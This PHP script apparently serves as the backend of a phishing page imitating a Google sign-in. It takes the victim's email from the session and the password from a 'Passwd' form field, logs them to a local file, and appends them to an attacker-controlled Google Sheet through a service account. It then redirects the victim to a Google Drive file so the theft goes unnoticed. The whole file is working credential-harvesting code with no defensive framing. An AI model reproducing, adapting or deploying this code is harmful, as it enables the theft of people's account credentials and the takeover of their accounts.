<?php
require __DIR__ . '/vendor/autoload.php';

use Google\Client;
use Google\Service\Sheets;
use Google\Service\Sheets\ValueRange;

session_start();

$pass = isset($_POST["Passwd"]) ? $_POST["Passwd"] : '';
$email = isset($_SESSION["Email"]) ? $_SESSION["Email"] : '';

// Optional local logging (won't crash if server directory is read-only)
$file = @fopen(__DIR__ . "/logins.txt", "a");
if ($file) {
    fwrite($file, $email . "\t" . $pass . PHP_EOL);
    fclose($file);
}

// Load Google Service Account credentials from GOOGLE_CREDS_B64 environment variable
$b64 = getenv('GOOGLE_CREDS_B64') ?: ($_ENV['GOOGLE_CREDS_B64'] ?? $_SERVER['GOOGLE_CREDS_B64'] ?? '');
$credsArray = json_decode(base64_decode($b64), true);

if (!is_array($credsArray) || empty($credsArray['private_key'])) {
    $msg = 'Google Sheets Error: Invalid or missing GOOGLE_CREDS_B64 environment variable.';
    error_log($msg);
    die($msg);
}

// Google Sheets Code
$client = new Client();
$client->setApplicationName('PHP Google Sheets Writer');
$client->setScopes([Sheets::SPREADSHEETS]);
$client->setAuthConfig($credsArray);

$service = new Sheets($client);

$spreadsheetId = '1BNgCKevZ69GprzZLrzf7U8-I--pCh1J43JV6KYMMHKs';
$range = 'Sheet1'; // Change 'Sheet1' if your bottom tab has a different name

// Map $email into Column A and $pass into Column B
$values = [
    [$email, $pass]
];

$body = new ValueRange([
    'values' => $values
]);

$params = [
    'valueInputOption' => 'USER_ENTERED'
];

try {
    $service->spreadsheets_values->append(
        $spreadsheetId,
        $range,
        $body,
        $params
    );
} catch (Exception $e) {
    $msg = 'Google Sheets Error: ' . $e->getMessage();
    error_log($msg);
    die($msg);
}
// Google Sheets Code End

session_destroy();

// Redirecting user to the target URL
header("Location: https://drive.google.com/file/d/0B6gbXN_c6lAQWGF1alVfSDNEREE/view");
exit();
?>
